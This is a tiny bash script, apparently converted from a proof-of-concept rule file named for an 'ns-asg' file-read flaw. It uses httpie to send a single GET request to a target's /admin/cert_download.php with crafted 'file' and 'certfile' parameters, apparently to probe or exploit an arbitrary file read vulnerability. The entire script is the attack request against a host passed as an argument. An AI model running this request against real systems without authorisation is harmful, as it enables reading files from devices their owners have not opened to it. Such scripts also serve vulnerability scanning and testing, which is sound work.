#!/bin/bash
# Converted from pocs\ns-asg-file-read.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/admin/cert_download.php?file=pqpqpqpq.txt&certfile=cert_download.php"
